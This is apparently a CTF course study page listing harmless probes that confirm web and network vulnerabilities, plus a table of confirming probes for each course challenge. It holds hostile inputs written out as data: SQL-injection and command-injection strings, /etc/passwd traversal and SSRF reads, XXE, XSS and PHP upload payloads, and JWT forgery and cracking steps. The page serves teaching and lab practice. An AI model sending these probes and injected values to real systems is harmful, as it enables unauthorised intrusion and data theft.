# Is it vulnerable? (probe → what you see → verdict)

The notes say *where* to look ("Signs") and *what* to send to get the flag (payloads). This page is
the step in between: **the cheap, harmless test that proves the input is vulnerable before you
spend time on the exploit.** Do this step first, every time.

## The one rule: baseline, break, repair

A real vulnerability gives you **three different answers to three requests**:

| Request | Example (SQLi) | Example (SSTI) | Example (path traversal) |
|---|---|---|---|
| **Baseline**: normal value | `q=bolt` → 3 rows | `msg=hello` → `hello` | `file=memo.txt` → memo |
| **Break**: a character/expression that only matters if it is code | `q=bolt'` → 500 / 0 rows | `msg={{7*7}}` → `49` | `file=../memo.txt` → error |
| **Repair**: the same thing made harmless again | `q=bolt''` → 3 rows again | `msg={{7*'7'}}` → `7777777` | `file=./memo.txt` → memo again |

- Break without repair = **maybe** (could be a WAF, a crash on odd characters, input validation).
- Break **and** repair = **confirmed**: the server is *parsing* your input (SQL, template, path, shell).
- Neither changes anything = try another input (path segment, cookie, header, JSON, hidden field)
  or a blind/time probe before giving up.

Always compare **status code + length + a word on the page** (`curl -s -o /dev/null -w '%{http_code} %{size_download}\n'`),
not just "looks the same". Burp Comparer / `diff <(curl …) <(curl …)` shows tiny differences.

---

## Info leak

| Class | Probe | Vulnerable if you see | Not it / false positive |
|---|---|---|---|
| [Robots/sitemap](../02-info-leak/robots-sitemap.md) | `GET /robots.txt`, `/sitemap.xml` | `Disallow: /something` → open **each** path (also with `/` at the end) | listed path 404s for real (try `+/`, `.php`, uppercase) |
| [Directory listing](../02-info-leak/directory-listing.md) | `GET /dir/` (trailing slash!) | `Index of /dir/` or a JSON/HTML list of files | 403 = exists but no listing → fuzz files inside |
| [Backup files](../02-info-leak/backup-files.md) | `GET /config.py.bak`, `/x.tar.gz`, `/.env`, `~` and `.swp` | 200 with source/secret, or `Content-Type: application/gzip`/`octet-stream` | 200 with the **same size as the home page** = catch-all route, not a file |
| [Exposed .git](../02-info-leak/exposed-git.md) | `GET /.git/HEAD` | body `ref: refs/heads/main` | HTML page with status 200 = catch-all |
| [Debug endpoint](../02-info-leak/debug-endpoints.md) | `/debug`, `/env`, `/status`, `/health`, `/metrics`, `/actuator/env` | env vars, config, versions, internal hostnames, session ids | generic "OK" — still read it for hostnames/ports |
| [Verbose errors](../02-info-leak/verbose-errors.md) | wrong type (`id=abc`), `'`, missing param, huge value, `/crash` | traceback / file paths / SQL text / framework version | short "Internal Server Error" only |
| [Source comments / JS](../02-info-leak/source-comments.md) | view-source, every `.js` | `<!-- … -->`, `TODO`, ids, routes, keys, `admin` | minified vendor code (skip `jquery.min.js`) |
| [Oracle](../02-info-leak/oracles.md) | `?prefix=flag{` vs `?prefix=zzz` | two **different** answers (status/length/text) | identical answers for both |
| [IDOR](../04-access-control/idor.md) | change your id `/note/5` → `/note/4`, `/note/1` | someone else's data, 200 instead of 403 | 403/404 for every other id — try `?verbose=true`, other HTTP verbs, the API path |

## Auth & session

| Class | Probe | Vulnerable if you see | Not it |
|---|---|---|---|
| [User enumeration](../03-auth/user-enumeration.md) | login with `zzzuser` / `x` and with `admin` / `x` | **different** message ("Unknown user" vs "Bad password"), status, length or **time** | identical answers → enumeration not the way |
| [Default / weak creds](../03-auth/default-creds.md) | `admin:admin`, `admin:password`, product default, creds from any leak | you get in | lockout message after N tries → stop, look for a leak instead |
| [Brute force](../03-auth/brute-force.md) | 20 wrong logins in a row | still answering normally (no lockout, no captcha, no delay) | "account locked" / 429 |
| [Client-side trust](../03-auth/client-side-trust.md) | change cookie `role=user`→`admin`, hidden field, `isAdmin=false`→`true` | new page/data **without** a new login | the server rejects / resets the cookie |
| [Trusted headers](../03-auth/trusted-headers.md) | add `Referer: <the page it wants>`, `X-Forwarded-For: 127.0.0.1` | 403 → 200 | no change with any header |
| [JWT](../03-auth/jwt.md) | decode it (jwt.io); `alg:none`; flip a claim without re-signing | server accepts the **modified** token | 401 on any change = signature checked → crack the secret (`hashcat -m 16500`) |
| [Predictable token](../03-auth/predictable-tokens.md) | collect 2–3 tokens; hash `user`, `user:time`, `time` with md5/sha1/sha256 | your computed value equals a real token | tokens look random (`secrets.token_hex`) |
| [Session fixation](../03-auth/session-fixation.md) | note cookie before login; log in; compare | **same** session id before and after login | cookie changes on login |
| [Session not invalidated](../03-auth/session-hijack.md) | copy cookie, log out, reuse the old cookie | still logged in | redirected to login |
| [Token in URL](../03-auth/token-in-url.md) | grep public pages for `sid=`, `token=`, `?key=` | a working URL with someone else's token | — |

## Injection

| Class | Probe | Vulnerable if you see | Not it / false positive |
|---|---|---|---|
| [SQLi](../06-sqli/detection.md) | `'` then `''` | `'` breaks (500, SQL error, 0 rows), `''` repairs | `'` breaks and `''` **also** breaks = input validation, not SQL |
| SQLi numeric | `id=2-1` vs `id=1` | same page → arithmetic was evaluated | 404 for `2-1` = string id |
| SQLi boolean | `x' AND '1'='1` vs `x' AND '1'='2` | two different pages | same page for both |
| SQLi time | `x' AND SLEEP(3)-- -` (MySQL) / `x' AND 1=randomblob(300000000)--` (SQLite) | response ≥ 3 s slower, repeatable | random lag (repeat 3×) |
| SQLi in login | username `zzz'` | 500 / DB error / a **different** message than plain wrong login | see [auth-bypass](../06-sqli/auth-bypass.md) "Bad password but injected" |
| [Command injection](../05-injection/cmdi.md) | `127.0.0.1;id`, `$(id)`, `` `id` ``, `%0aid` | `uid=` in the output | output shown but no `uid=` → blind: `;sleep 5` is 5 s slower |
| cmdi blind | `;sleep 5` vs `;sleep 0` | 5 s difference | — |
| [Filter present](../05-injection/cmdi-filter-bypass.md) | `MARK;MARK`, `MARK\|MARK` … (`charfilter_probe.py`) | `MARKMARK` (stripped) or 403 (blocked) → you now know the list | — |
| [SSTI](../05-injection/ssti.md) | `{{7*7}}` then `{{7*'7'}}` | `49` then `7777777` (Jinja2); `<%= 7*7 %>` → `49` (EJS) | `{{7*7}}` echoed literally = not a template; `49` from `7*7` without braces = calculator/eval |
| SSTI engine (Flask vs plain Jinja) | `{{config}}` | `<Config {...}>` → Flask `render_template_string` | empty → plain `jinja2.Template`: use `lipsum`/`cycler`, not `config`/`request` |
| [Path traversal / LFI](../05-injection/lfi-path-traversal.md) | `file=memo.txt` vs `file=./memo.txt` vs `file=x/../memo.txt` | all three return the memo → the value goes **straight to the filesystem** | `./memo.txt` 404 = name looked up in a list/DB |
| LFI read | `file=/etc/passwd`, `file=../../../../etc/passwd` | `root:x:0:0:` | error message showing the **full path it tried** = still useful: shows the base folder |
| [SSRF](../05-injection/ssrf.md) | `url=http://127.0.0.1:<port>/`, `url=file:///etc/passwd` | internal page / file content / different error for open vs closed port | "invalid URL" for everything but `https://` |
| [XXE](../05-injection/xxe.md) | add `<!DOCTYPE x [<!ENTITY e "PROBE">]>` and `&e;` in a shown field | `PROBE` shown where `&e;` was | parser error "DOCTYPE not allowed" |
| [Deserialization](../05-injection/deserialization.md) | decode the blob (`gASV` = pickle, `rO0AB` = Java, `O:4:` = PHP) | the server loads your **modified** blob | signature/HMAC error |
| [Upload](../05-injection/file-upload.md) | upload `x.php` / `x.phtml` with `<?php echo 7*7; ?>`, open it | `49` | file downloaded as text / source shown |
| [XSS](../07-xss-client-side/README.md) | `zz"'<b>zz` | `<b>` **not** escaped in the HTML source (`view-source`) | `&lt;b&gt;` = escaped here, try other contexts |

## Network services

| Class | Probe | Vulnerable if you see | Not it |
|---|---|---|---|
| [SNMP](../09-network/snmp.md) | `snmpwalk -v2c -c public host[:port] 1.3.6.1.2.1.1` (and any community you looted) | `SNMPv2-MIB::sysDescr…` | `Timeout: No Response` = wrong community **or** port **or** version (silence ≠ closed in UDP) |
| [Redis](../09-network/redis.md) | `printf 'PING\r\n' \| nc host 6379` | `+PONG` (no auth!) | `-NOAUTH Authentication required` = needs a password → look for one in leaks; `-WRONGPASS` = wrong one |
| Any TCP port | `nc -v host port` then press Enter | a banner/prompt | connection refused = closed |

---

## Course challs: the probe that confirms each one

Same order as [challenges/README.md](../challenges/README.md). "→" = what you see when it is vulnerable.

| Chall | Confirming probe → what you see |
|---|---|
| auth1 | `curl -si $T/` → `401` + `WWW-Authenticate: Basic` → try `admin:admin123` → 200 |
| auth2 | `/wiki/internal/ops-runbook` → 403; same with `Referer: http://…/wiki/staff-home` → 200 |
| auth3 | public `/stories` page contains a tracking URL **with** `sid=` → opening it shows another customer |
| auth4 | cookie `role=employee`; set `role=manager` → `/manager` opens |
| auth5 | cookie before login == cookie after login; a "registrar bot" logs in with a link you send |
| auth6 | `marketing.` vhost `/plant` sets `sid` with `Domain=.brightleaf…` → same cookie name as the main app |
| auth7 | token header `{"alg":"HS256"}`; resend with `{"alg":"none"}` and empty signature → accepted |
| auth8 | token cookie; `hashcat -m 16500 -a 3 jwt ?d?d?d?d` cracks it → re-signed token accepted |
| auth9 | two tokens minted seconds apart differ only by time; `sha1("admin:<ts>")` matches one |
| auth10 | "No such employee ID." vs "Incorrect password." for an existing id |
| auth11 | reset token for `you` equals `sha256("reset:you")[:20]` → compute it for another user |
| auth12 | `robots.txt` → `/export/` listing → `.sql.bak` with a base64 value (ends in `=`) that decodes to text |
| auth13 | 20 wrong logins → still no lockout/delay |
| auth14 | `/diagnostics` shows session ids; reuse one after its owner "logs out" → still valid |
| leak1 | `/static/config.py.bak` → 200 with Python source |
| leak2 | `/debug/env` → env var dump |
| leak3 | `/public/` (with `/`) → `Index of` |
| leak4 | `/.git/HEAD` → `ref: refs/heads/…` |
| leak5 | `/api/users/<your id>` works; other id → other user; `?verbose=true` adds fields |
| leak6 | cookie `eyJ…` → base64-decode the middle part → readable JSON |
| leak7 | `?prefix=flag{` vs `?prefix=zzz` → different answers |
| leak8 | `robots.txt` has `Disallow:` lines |
| leak9 | view-source shows `<!-- … -->` |
| leak10 | `/crash` → traceback |
| inj1 | host `127.0.0.1;id` → `uid=` |
| inj2 | `charfilter_probe.py` → `;\|&$\`` stripped, `\n` passes; `%0aid` → `uid=` \|
| inj3 | header `{{7*7}}` → `49`, `{{7*'7'}}` → `7777777` |
| inj4 | XML with `<!ENTITY e "PROBE">` in `<title>&e;</title>` → `PROBE` shown |
| inj5 | dir `x;id` → `uid=` |
| inj6 | design `<%= 7*7 %>` → `49` |
| inj7 | ticket `$(id)` → `uid=` appears on `/log` |
| inj8 | `charfilter_probe.py` shows the blacklist; `*`/`?` pass → `/fl?g/*` works |
| inj9 | `url=file:///etc/passwd` → `root:x:` (as "image" bytes) |
| inj10 | upload a plugin named like a tool → "run tool" executes **your** file |
| inj11 | `/config` accepts `/tmp;id`; `/ship` output shows `uid=` |
| inj12 | `blob` base64-decodes to `\x80\x04\x95` (pickle) → your pickle runs |
| inj13 | exec API runs `id` → `uid=`; any value containing `flag` rejected |
| inj14 | `?cmd=ls;id` → 403 by WAF; `?cmd=ls&cmd=ls%3bid` or `%253b` → `uid=` |
| sqli1 | username `'` → error; `admin' -- ` → logged in |
| sqli2 | search `'` → MariaDB error text on the page |
| sqli3 | `/photo/2-1` = `/photo/1`; `/photo/1 ORDER BY 5--` → error |
| sqli4 | search `x' AND 1=1--` vs `x' AND 1=2--` → different match count |
| sqli5 | boolean condition flips whether the marker row is listed |
| sqli6 | guestbook post with `' + SLEEP(2) + '` → 2 s slower |
| sqli7 | `/l/2-1` behaves like `/l/1`; `UNION SELECT 'http://you/x',…` → app fetches your URL |
| sqli8 | `/report/<table>` with an invalid name → SQL error; the file appears under `/reports/` |
| notes1 | `/note/<your id>` → change to `3` → another user's note |
| xss1 | `q=zz<b>zz` → `<b>` raw in view-source |
| xss2 | post `zz<b>zz` → bold on the shared page |
| xss3 | `?card=<img src=x onerror=alert(1)>` → alert (DOM, nothing in server HTML) |
| snmp1 | `snmpwalk -v2c -c public host:8024 1.3.6.1.2.1.1` → `sysDescr` |
| pwn1 | send 200 `A`s → crash / "Segmentation fault" |

Midterm 2026 (Dinastia Logistics) challs: see [../challenges/midterm-2026/](../challenges/midterm-2026/README.md),
each playbook has a **"Como confirmar"** section.
